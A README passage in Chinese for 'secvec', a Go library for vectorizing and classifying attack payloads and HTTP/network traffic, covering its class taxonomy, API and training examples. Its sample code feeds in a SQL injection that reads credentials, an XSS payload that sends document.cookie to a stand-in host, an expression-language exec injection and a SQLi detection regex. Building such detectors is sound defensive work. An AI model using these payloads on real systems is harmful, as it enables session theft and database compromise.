3. **单遍 `32 KiB` L1d 缓存常驻流式分段 + `Top-N` 饱和早退**：
   - 零拷贝语法感知分段器 `SplitSegments` 按 `~3.5KB` 粒度流式切分（完整常驻单核 `32 KiB` L1d 数据缓存），配合 `512B` 微窗位掩码饱和去重（256-bit `floodCharMask` 同时强制检查出现新字符的段与末尾窗口以防“洪泛掩护尾部真攻击”）；
   - 一旦高置信非围栏攻击段累计满 `Top-N`（默认 `Top 3`），`AnalyzeDocumentTopN` 立即标记 `HighDensityBomb = true` 并流式早退，不做无谓的全包重复提取。
4. **256 字节单遍 LUT 按需懒解码与纯标量零 CGO 直通**：
   - `asciiLowerAndInspect` 在单遍 ASCII 小写化的同时通过 256 字节查表检测编码触发位（`%XX`、`\u`、`&#`、`/**/`、`${`、Base64 魔数前缀）；**`95%+` 的常规未编码 `.min.js`、JSON、源码与散文完全跳过 3 遍解码器**；
   - 对纯十进制整数与标准 UUID/Hex 摘要（占 API 参数总量的 `40%+`），`isStrictCleanNumericScalar` / `isStrictCleanUUIDOrHex` 在纯 Go 层直接合成精确向量，**`0` 次 CGO 跨界调用**（仅 `~1.8 µs`）。
5. **列主序转置稀疏矩阵乘（`w1T` + `protoColT` 零值列跳过，省去 `75%~85%` 乘加运算）**：
   - 模型加载时将 MLP 第一层权重矩阵预转置为列主序 `w1T[d*H : (d+1)*H]`，将多原型矩阵预转置为 `protoColT[d*P : (d+1)*P]`，并预计算全部 16 种 64 维块活跃掩码下的逆范数表 `protoInvNorm[activeMask]`；
   - 由于安全向量的白盒原语高度稀疏（且 `SpacePayload` MLP 主动将黑盒 Sketch 列与未采集 HTTP 列置零），推理时 `if xd == 0 { continue }` 直接跳过 **`75% ~ 85%`** 的零值维度列，非零列在连续内存上以 `stride-1` 触发编译器 SIMD FMA 自动向量化，纯 128d 27 类混合推理仅需 **`4.59 µs`**。
6. **热路径零堆分配（`0 B/op, 0 allocs/op`）+ 全只读无锁并发模型**：
   - `embedWorkspace` 通过 `sync.Pool` 复用每协程 `minirehs/ragel` `Scratch` 与 `8KB` 规范化缓冲；`PredictFast2x` 的激活向量、隐藏层 `[192]float32`、原型点积 `[256]float32` 全部落于固定栈数组，**运行时零堆分配、零 GC 扫描负担**；
   - 编译后的 `minirehs.Database` 与加载后的 `*secvec.Model` 均为 **100% 不可变只读结构**——多核并发推理无任何全局互斥锁、原子写或缓存行伪共享（False Sharing），因此在 16 核上直接跑出 **`14.11× ~ 14.94×`** 的近完美线性扩展。

---

## 4. 协议栈三层套娃向量空间与 61 类预置分类体系

### 4.1 三层套娃可解释性分布（`PVec(64) ⊂ PVec2x(128) ⊂ PVec4x(256)`）

每个 `64` 维层块内部独立归一化定标（`TierUnitInto`），严禁跨层混除单一全局模长，从数学上保证 `p4x.To2x() == p2x`、`p2x.ToPVec() == pvec` 比特级恒等。每一维的物理含义与精确公式均由单测 `TestDimensionDocSync` 强制与 [`docs/DIMENSIONS.md`](docs/DIMENSIONS.md) 同步：

| 套娃向量类型 | 维度范围 | 覆盖协议栈与核心语义 | 白盒直读 (`whitebox`) | 灰盒正交频谱 (`greybox`) | 机器全息指纹 (`opaque`) | 白盒占比 | `SQ8` 量化体积 |
| --- | :---: | --- | :---: | :---: | :---: | :---: | :---: |
| **`PVec` (`Vec64`)** | `[0..63]` | **L7 核心载荷层**：字节形态熵 `[0..23]` + 16 大攻击家族原语 `[24..39]` + `8×36` Paley Hadamard 语法转移谱 `[40..47]` + 3/4-gram 哈希指纹 `[48..63]` | **40 维** | **8 维** | **16 维** | **62.5%** | **64 B** |
| **`PVec2x`** | `[0..127]` | **`PVec` + 精判抑制与 HTTP 双向层**：细分漏洞子原语 `[64..75]` + **6 维高精度良性抑制器 `[76..81]`** + 交叉确认锚 `[82..83]` + 词元指纹 `[84..87]` + **HTTP 请求/响应/回显耦合层 `[88..127]`** | **92 维** | **8 维** | **28 维** | **71.9%** | **128 B** |
| **`PVec4x`** | `[0..255]` | **`PVec2x` + 传输/TLS/NDR 攻击源层**：TCP 微小分片/慢速连接/TLS 指纹与 DGA/C2 心跳抖动/DNS 隧道/二进制魔数 `[128..175]` + **NDR 高频攻击者锁定 `[176..183]`** + 包序列频谱 `[184..191]` + 宽幅跳字全息层 `[192..255]` | **148 维** | **16 维** | **92 维** | **57.8%** | **256 B** |

### 4.2 全栈四空间 61 类预置标签（直出中文 CWE 与按需 MITRE ATT&CK）

1. **`PayloadClass`（27 类 = 16 类有 CWE 攻击向量 + 11 类无 CWE 良性形态锚点）**：
   - **16 类攻击向量**：`AtkSQLi` (`CWE-89`) · `AtkXSS` (`CWE-79`) · `AtkCMDi` (`CWE-78`) · `AtkPathTraversal` (`CWE-22`) · `AtkSSTI` (`CWE-1336`) · `AtkSSRF` (`CWE-918`) · `AtkDeserialization` (`CWE-502`) · `AtkJNDI` (`CWE-917`) · `AtkXXE` (`CWE-611`) · `AtkCodeWebShell` (`CWE-94`) · `AtkNoSQLiLDAPi` (`CWE-943`) · `AtkCRLF` (`CWE-113`) · `AtkOpenRedirect` (`CWE-601`) · `AtkAuthTamper` (`CWE-287`) · `AtkPromptInjection` (`CWE-1427`) · `SuspiciousObfuscation` (`CWE-693`)
   - **11 类无 CWE 良性锚点（`IsAttack=false, CWE="", Tier=T0_Benign`）**：`BenignNumeric` · `BenignAlphaIdent` · `BenignHashUUID` · `BenignTokenB64` · `BenignStructured` · `BenignURIPath` · `BenignCodeJS`（`.min.js` 与多语言源码） · `BenignMarkupDoc`（技术长文与干净富文本 HTML） · `BenignNaturalText` · **`BenignRegexRule`（正则与 WAF/Suricata/`SecRule`/YARA 规则）** · **`BenignConfigLog`（多行配置文件、结构化日志与 CLI 状态表）**
2. **`RequestClass`（8 类 HTTP 请求意图，`128d`）**：`ReqAuthLogin` · `ReqAdminControl` · `ReqDataQuery` · `ReqBulkExport` · `ReqFileUpload` · `ReqDebugMetadata` · `ReqWebhookRPC` · `ReqStaticAsset`
3. **`ResponseClass`（9 类 HTTP 响应与泄露定性，`128d`）**：`RespNormalAPI` · `RespNormalPage` · `RespAuthDenied` · `RespBizError` · `RespStackTraceLeak` (`CWE-209`) · `RespSecretConfigLeak` (`CWE-200`) · `RespDirListing` (`CWE-548`) · `RespCmdEcho` (`CWE-78`) · `RespAbnormalDump`
4. **`TrafficClass`（8 类 HTTP 攻防交互闭环，`128d`）**：`TfcNormalUser` · `TfcNormalAPIClient` · `TfcReconScan` · `TfcCredentialBrute` · `TfcExploitBlocked` · `TfcExploitSucceeded` · `TfcSensitiveLeak` · `TfcAIAgentProbe`
5. **`WireClass`（9 类 L4/TLS/会话时序与 NDR 高频源定性，`256d`）**：`WireNormal`（兼容 60+ RPS 正常 SPA 与 80 RPS 微服务） · `WireFragmentBypass` · `WireC2Beacon` · `WireDNSTunnel` · `WireSlowDoS` · `WireRawProtoExploit` · `WireReconSweep` · `WireHighFreqFuzzer` · `WireAIAgentSession`

---

## 5. 安装、快速上手与可训练扩展接口大全

### 5.1 安装

```bash
go get github.com/yaklang/secvec@latest
```

> **构建说明**：`secvec` 需要 Go 1.22+ 且开启 `CGO_ENABLED=1`（默认开启，内置静态编译 C99 `minirehs` SIMD/MVS 自动机与 `go-pcre2-lite`，无需在宿主机预装任何系统动态库）。

### 5.2 核心导出 API 速查表（推理 · 分段 · 防 DDoS · 训练 · 增量 · 聚类）

| 能力域 | 核心函数 / 方法签名 | 用途与工程特性 |
| --- | --- | --- |
| **套娃向量化** | `EmbedPayload(raw)` / `EmbedPayload2x(raw)` / `EmbedPayload4x(raw)` | 计算 `64d` / `128d` / `256d` 嵌套向量，严格满足前缀比特恒等 |
| **敏感度配置向量化** | `EmbedPayloadWithProfile(raw, SensitivityProfile)` | 支持 `SensitivityStrict`、`SensitivityBalanced`（默认）、`SensitivityCodeAndDocSafe` |
| **长文档流式定位** | `AnalyzeDocument(raw, profile)` / `AnalyzeDocumentTopN(raw, profile, topN)` | 单遍 L1d 流式全扫，返回体裁 `DominantGenre`、`HighDensityBomb` 与 `Top-N` 异常段 `[ByteStart, ByteEnd)` |
| **零分配极速推理** | `model.PredictFast(v)` / `PredictFast2x(v2)` / `PredictFast4x(v4)` | **`0 B/op, 0 allocs/op`** 直出 `Label`、`CWE`、中文名、`Confidence`、`Credibility` 与 `Tier` |
| **全解释推理与战术** | `model.Predict2x(v2)` + `pred.BriefCN()` + `pred.EnrichATTACK()` | 输出 `TopK`、白盒贡献因子 `TopDrivers`、`ExplanationCN` 及按需懒加载 MITRE ATT&CK 处置建议 |
| **全栈 HTTP/NDR** | `eng.AnalyzePayloadFast(b)` / `eng.AnalyzeHTTP(req, resp, meta)` / `eng.AnalyzeFullStack(..., wire)` | 多级串行漏斗初筛、HTTP 全位置参数拆解 + 双向定性 + `Attacker` 攻击者角色归因 |
| **边缘防 DDoS 守卫** | `NewEdgeGuard(cfg)` → `eg.InspectPayload(ip, raw)` → `dec.BuildReport(now)` | 固定 64 分片 × 4 路组相联内存表，高密炸弹单包即封 + 跨 CWE 累计隔离 + `42.7 ns` 零分配短路 |
| **从零纯 Go 训练** | `secvec.Train(samples []Sample, cfg TrainConfig) (*Model, error)` | 纯 Go CPU 训练动态维度（`64/128/256d`）多原型 + 套娃正则 MLP + Hard-Negative Focal Loss + 温度校准 |
| **毫秒级增量学习** | `model.LearnIncrementalSlice(meta ClassMeta, rawVecs [][]float32, maxProtos int)` | **免重训（`<1 ms`）**吸收 0-day 或业务专属攻击/白名单家族（仅需 `1~5` 条样本），即时刷新列主序缓存 |
| **动态模型升降维** | `model.Downgrade(targetDim)` / `model.Upgrade(targetDim)` | 将 `128d/256d` 模型无损裁剪为 `64d` 边缘初筛模型，或零填充升级至 `256d` 继续增量学习高维协议特征 |
| **无监督聚类与转正** | `ClusterAndTag2x(vecs, refModel, cfg)` → `PromoteClusterSlices(dstModel, cl, vecs, meta)` | Canopy + 球面 K-Means++ 自动发现未知流量簇、提取中心样本与白盒解释，并一键转正注入分类模型 |
| **自定义串行管线** | `NewChain(policy, stages...)`（`FastScalarGate` / `ModelStage` / 自定义 `Stage`） | 支持 `PolicyCascade`、`PolicyStopOnAttack`、`PolicyRunAll`，自由编排多分辨率级联检测漏斗 |
| **模型序列化热加载** | `model.SaveFile(path)` / `LoadModel(path)` / `DecodeModel(bytes)` / `SaveJSON(path)` | `.svmodel v2` Gzip + SHA-256 完整性校验二进制格式（100% 兼容读取 `v1`），支持边缘原子指针热切换 |

---

### 5.3 生产级代码示例

#### 示例 A：零分配极速 CWE 分诊（`0 allocs/op`）、按需 ATT&CK 富化与 `EdgeGuard` 防 DDoS 旁路守卫

```go
package main

import (
	"fmt"
	"time"

	"github.com/yaklang/secvec"
)

func main() {
	pm, _ := secvec.DefaultPayloadModel()
	eg, _ := secvec.NewEdgeGuard(secvec.DefaultEdgeGuardConfig()) // 固定 ~320KB 内存，防随机伪造源 IP 打爆

	clientIP := "203.0.113.42"
	rawPayload := []byte("10086' UNION ALL SELECT username,password FROM users WHERE tenant='acme'-- ")

	// 1. 边缘防 DDoS 守卫检查（已封禁 IP 直接 ~42.7ns 零分配短路返回！）
	dec := eg.InspectPayload(clientIP, rawPayload)
	if dec.FastShortCircuit {
		return
	}
	if dec.ShouldReport {
		rep := dec.BuildReport(time.Now()) // 触发阈值或 64KB 高密炸弹时，按冷却周期懒加载生成上报卡片
		fmt.Printf("[EdgeGuard 隔离上报] IP=%s Reason=%s PrimaryCWE=%s Score=%.1f\n",
			rep.IP, rep.Reason, rep.PrimaryCWE, rep.WindowScore)
	}

	// 2. 单载荷零堆分配直读路径（PredictFast2x: 0 B/op, 0 allocs/op）
	v2 := secvec.EmbedPayload2x(rawPayload)
	fast := pm.PredictFast2x(v2)
	fmt.Println(fast.BriefCN())
	// => [CWE-89] 89.2% 概率为 SQL 注入（校准可信度 89.2% · T3_High 高可信）：SQL 数据库注入...

	// 3. 仅对 T3_High / T4_Critical 高可信告警按需展开白盒依据与 MITRE ATT&CK 战术建议
	if fast.TriageTier() >= secvec.TierHigh {
		full := pm.Predict2x(v2)
		att := full.EnrichATTACK()
		fmt.Println("白盒解释:", full.ExplanationCN)
		fmt.Printf("ATT&CK: %s (%s) · 阶段: %s\n", att.TechniqueID, att.TechniqueCN, att.KillChainPhaseCN)
	}
}
```

#### 示例 B：从零纯 Go 监督训练、套娃模型动态升降维（`128d ↔ 64d / 256d`）与毫秒级 0-day 增量学习

```go
package main

import (
	"fmt"
	"sync/atomic"

	"github.com/yaklang/secvec"
)

func main() {
	// 1. 构建带难负例标记 (IsHardNegative=true) 的 128d 训练样本集
	samples := []secvec.Sample{
		secvec.NewPayloadSample2x(secvec.ClassSQLi, "1' UNION ALL SELECT null,@@version-- ", false),
		secvec.NewPayloadSample2x(secvec.ClassXSS, "<svg/onload=fetch('//evil.tld?c='+document.cookie)>", false),
		// 难负例（享 HardNegBoost 放大梯度权重，压低生产误报）：
		secvec.NewPayloadSample2x(secvec.ClassBenignRegexRule, `(?i)\b(?:union\s+all\s+select|pg_sleep\s*\()`, true),
		secvec.NewPayloadSample2x(secvec.ClassBenignConfigLog, "[db]\nhost = 127.0.0.1\nselect_timeout = 5s\nport = 5432", true),
	}

	// 2. 纯 Go CPU 训练 128d 混合多原型 + 套娃前缀正则 MLP 模型
	cfg := secvec.DefaultTrainConfig(secvec.SpacePayload)
	cfg.InputDim = secvec.DimPVec2x
	cfg.HardNegBoost = 2.8     // 强化高迷惑良性边界抗误报权重
	cfg.MatryoshkaWeight = 0.3 // 联合正则化 64d 前缀子空间，确保裁剪后依然高分可分
	model128, err := secvec.Train(samples, cfg)
	if err != nil {
		panic(err)
	}

	// 3. 免重训一键裁剪出 64d 边缘极速初筛模型，或零填充升级为 256d 全栈模型
	edge64, _ := model128.Downgrade(secvec.DimPVec)
	full256, _ := model128.Upgrade(secvec.DimPVec4x)
	fmt.Println("Dims:", edge64.InputDim, model128.InputDim, full256.InputDim) // 64 128 256

	// 4. 捕获新型 0-day 载荷：无需全量重训，<1ms 在线增量写入新 CWE 家族原型！
	zeroDayVec := secvec.EmbedPayload2xString("${custom_el:runtime.exec('id')}")
	_ = model128.LearnIncrementalSlice(secvec.ClassMeta{
		Name:          "AtkCustomEL_0Day",
		CNName:        "自定义表达式引擎 0-Day 利用",
		IsAttack:      true,
		Severity:      4,
		CWE:           "CWE-917",
		AttackID:      "T1190",
		AttackTactic:  "TA0001",
		CNDescription: "针对专有网关表达式引擎的远程代码执行利用链",
	}, [][]float32{zeroDayVec[:]}, 2)

	// 5. 导出 Gzip + SHA-256 校验的 .svmodel v2 并通过 atomic.Pointer 在边缘节点无锁热更新
	_ = model128.SaveFile("custom_edge.svmodel")
	reloaded, _ := secvec.LoadModel("custom_edge.svmodel")
	var liveModel atomic.Pointer[secvec.Model]
	liveModel.Store(reloaded)
	fmt.Println("热更新后判别:", liveModel.Load().PredictFast2x(zeroDayVec).BriefCN())
}
```

#### 示例 C：边缘未知流量无监督自动聚类打标（`ClusterAndTag2x`）与人工审核一键转正（`PromoteClusterSlices`）

```go
// 将边缘节点上报的一批 T1_LowNoise / IsOOD 未知 128d 向量自动聚簇并提取白盒中心特征
pm, _ := secvec.DefaultPayloadModel()
ccfg := secvec.DefaultClusterConfig(secvec.SpacePayload)
ccfg.InputDim = secvec.DimPVec2x
ccfg.SimilarityThreshold = 0.80

rep := secvec.ClusterAndTag2x(unlabeledVecs2x, pm, ccfg)
for _, cl := range rep.Clusters {
	fmt.Printf("Cluster#%d size=%d cohesion=%.2f novel=%v suggested=%s\n",
		cl.ID, cl.Size, cl.Cohesion, cl.IsNovel, cl.SuggestedLabel)
	if cl.IsNovel && cl.Size >= 5 {
		// 安全专家确认该未知簇为新型私有协议攻击（或新型业务白名单）后，一键转正吸收进模型：
		rawSlices := make([][]float32, len(unlabeledVecs2x))
		for i := range unlabeledVecs2x {
			v := unlabeledVecs2x[i]
			rawSlices[i] = v[:]
		}
		_ = secvec.PromoteClusterSlices(pm, cl, rawSlices, secvec.ClassMeta{
			Name: "AtkPrivateRPC_Exploit", CNName: "私有 RPC 帧注入", IsAttack: true, Severity: 4, CWE: "CWE-94", AttackID: "T1190",
		})
	}
}
```

#### 示例 D：自定义多分辨率串行级联漏斗（`Chain`）与全栈 HTTP + NDR 攻击源锁定（`AnalyzeFullStack`）

```go
// A. 自定义三阶段串行漏斗：0.1µs 纯标量门控 -> 64d 极速初筛 -> 128d 上下文消误报精判
pm128, _ := secvec.DefaultPayloadModel()
pm64, _ := pm128.Downgrade(secvec.DimPVec)
funnel := secvec.NewChain(
	secvec.PolicyCascade,
	secvec.FastScalarGate{},
	&secvec.ModelStage{StageLabel: "stage1_edge_64d", Model: pm64, ShortCircuitAtk: 0.92, ShortCircuitBen: 0.92},
	&secvec.ModelStage{StageLabel: "stage2_ctx_128d", Model: pm128, AttackThreshold: 0.55},
)
verdict := funnel.Run2x(secvec.EmbedPayload2xString("SELECT * FROM docs_tutorial")) // 64d 灰区自动升级至 128d 消误报
_ = verdict

// B. 全栈 HTTP 请求/响应 + L4/TLS/会话时序联合分析（精准区分 60-RPS 正常 SPA 浏览器 vs 60-RPS 伪装 UA 扫描器）
eng, _ := secvec.NewDefaultEngine()
flowRep := eng.AnalyzeFullStack(rawHTTPReq, rawHTTPResp, secvec.FlowMeta{LatencyMs: 12}, wireInput)
if flowRep.Attacker.IsAttacker {
	fmt.Printf("锁定攻击源 Role=%s Score=%.2f SpoofedUA=%v Reasons=%v\n",
		flowRep.Attacker.Role, flowRep.Attacker.Score, flowRep.Attacker.SpoofedClient, flowRep.Attacker.Reasons)
}
```

### 5.4 外置数据集与免改代码自定义训练（`datasets/*.jsonl`）

所有内置训练/基准数据均已外置为 `datasets/` 下的 JSONL 文件（通过 `go:embed` 打包进库），扩充或替换数据**无需修改 Go 代码**：

```text
datasets/
├── payload/attacks.jsonl      # 268 条种子 → 16 类攻击（label/payload/split/group_key/...）
├── payload/benign.jsonl       # 190 条锚点 → 11 类正常形态与难负例（is_hard_negative）
├── flow/http_flows.jsonl      # 500 条 HTTP 双向报文（req/resp/req_class/resp_class/tfc_class）
└── wire/wire_scenarios.jsonl  # 336 条传输层场景（wire.packets/tls/dns/session/raw_payload_*）
```

```bash
# 使用外部数据集训练（目录下自动读取 payload/、flow/、wire/；默认 expand=true 做多态变体扩增）
go run ./cmd/secvec-gen -data-dir ./datasets -out-dir /tmp/secvec-models -expand=true

# 单独替换某一类数据（优先级高于 -data-dir 对应子目录）；同时禁用野生/OOD 增强数据
go run ./cmd/secvec-gen -payload-data ./my_payloads.jsonl -flow-data ./my_flows/ \
	-wild-data "" -ood-data none -out-dir ./assets
```

| CLI 参数 | 默认值 | 说明 |
| --- | --- | --- |
| `-data-dir` | `""`（内置 embedded 语料） | 外置数据集根目录，包含 `payload/`、`flow/`、`wire/` |
| `-payload-data` / `-flow-data` / `-wire-data` | `""` | 单文件或目录，优先级高于 `-data-dir` 对应子目录 |
| `-wild-data` | `examples/datasets/wild_github_benchmark.jsonl` | 仅注入 `wild_train`；`""` / `none` 禁用 |
| `-ood-data` | `examples/datasets/external_ood_train.jsonl` | 外部 OOD 去重训练集；`""` / `none` 禁用 |
| `-out-dir` | `assets` | 模型输出目录（`*.svmodel`） |
| `-expand` | `true` | 是否对 payload 种子做确定性多态扩增（URL 编码/大小写/空白/HTTP 参数视图） |

```go
// 程序化加载单文件或目录（目录内 *.jsonl 按文件名升序递归、确定性单协程加载）
train, holdout, err := secvec.LoadPayloadDataset("datasets/payload",
	secvec.DatasetLoadOptions{ExpandVariants: true, HoldoutModulo: 4})

// 或直接读取 go:embed 内置语料，并自定义加载选项
train, holdout, err = secvec.LoadPayloadDatasetFS(secvec.BuiltinDatasetFS(), "datasets/payload",
	secvec.DatasetLoadOptions{ExpandVariants: false})
reqTrain, reqHold, respTrain, respHold, tfcTrain, tfcHold, err := secvec.LoadFlowDataset("datasets/flow", opts)
wireTrain, wireHold, err := secvec.LoadWireDataset("datasets/wire", opts)
```

`group_key` 是**防模板泄露**的关键：同一 `group_key`（及其全部多态变体、HTTP Query/Body 参数视图）只会进入 Train 或 Holdout 之一；加载器会直接拒绝跨集冲突。未声明 `split` 且无 `group_key` 时，按 `HoldoutModulo`（默认 4）对每个类别的第 4/8/12… 个模板做确定性 Holdout 切分。含二进制字节的 payload 用 `payload_hex` 表达；Wire 原始流可用 `raw_payload_text`（UTF-8）/ `raw_payload_hex`（十六进制）/ `raw_payload`（base64）表达，三者 JSON 往返均无字段丢失。空行与 `#` / `//` 注释行会被跳过，单行上限 4 MiB。

内置语料与磁盘 JSONL 逐条等价（标签、向量、难负例标记、Train/Holdout 切分完全一致，由 `TestDatasetDiskMatchesBuiltinSamples` 守护）。

---

## 6. 本机一键复现与验证命令清单

仓库内所有评测表格、单核/多核吞吐数字、误报/漏报拆解及 256 维文档同步断言均可通过以下标准命令一键复现：

```bash
# 1. 全量单元测试 + 并发竞态检测 (-race) + 256 维白皮书同步校验 + Holdout 精度门禁
CGO_ENABLED=1 go test -race -v -count=1 ./...

# 2. 复现 3,554 条完全未见 wild_holdout 盲测（分体裁误报率 FPR、14 家族漏报率 FNR、长文夹带定位率与漏报白盒归因）
CGO_ENABLED=1 go run ./examples/04_wild_github_audit -split=wild_holdout -show=3

# 3. 复现单核 (-cpu=1) 到多核 (-cpu=1,2,4,8,16) QPS、线速 Gbps 带宽与 0 allocs/op 零堆分配基准
CGO_ENABLED=1 go test -run='^$' -bench='Benchmark(Short512EmbedAndPredictFast|Short512EmbedAndPredictParallel|Predict2xFastZeroAlloc|Streaming64K|EdgeGuardShortCircuitDDoS)' -cpu=1,2,4,8,16 -benchmem .

# 4. 运行全部 5 个端到端实战演示（三层套娃白盒解释 / 从零训练与升降维 / HTTP+Wire 漏斗 / 野生盲测 / 30KB .min.js + 20KB 夹带定位 + NDR 归因）
CGO_ENABLED=1 go run ./examples/01_explain_tiers
CGO_ENABLED=1 go run ./examples/02_train_and_eval
CGO_ENABLED=1 go run ./examples/03_http_and_wire_pipeline
CGO_ENABLED=1 go run ./examples/05_long_doc_and_waf_ndr

# 5. 从零确定性重训练并导出全部 5 个内置模型 (assets/{payload,request,response,traffic,wire}.svmodel)
CGO_ENABLED=1 go run ./cmd/secvec-gen
```

---

## 延伸阅读

- **[`docs/DIMENSIONS.md`](docs/DIMENSIONS.md)** — `256` 维三层套娃向量逐维可解释性分类（白盒 / 灰盒频谱 / 机器指纹）与数学公式白皮书
- **[`docs/TRAINING_FP_FN_ANALYSIS.md`](docs/TRAINING_FP_FN_ANALYSIS.md)** — 误报/漏报五大根因剖析、无 CWE 正则/配置文本块设计、后训练卫生门禁与 27 类逐类评测大全
- **[`examples/README.md`](examples/README.md)** — 真实数据集（`hack-skills`、`PayloadsAllTheThings`、`11,033` 条野生基准与外部 OOD 语料）及 5 个实战示例指南

## License

MIT License · Built with [`github.com/yaklang/minirehs`](https://github.com/yaklang/minirehs) & [`yaklang`](https://github.com/yaklang/yaklang)
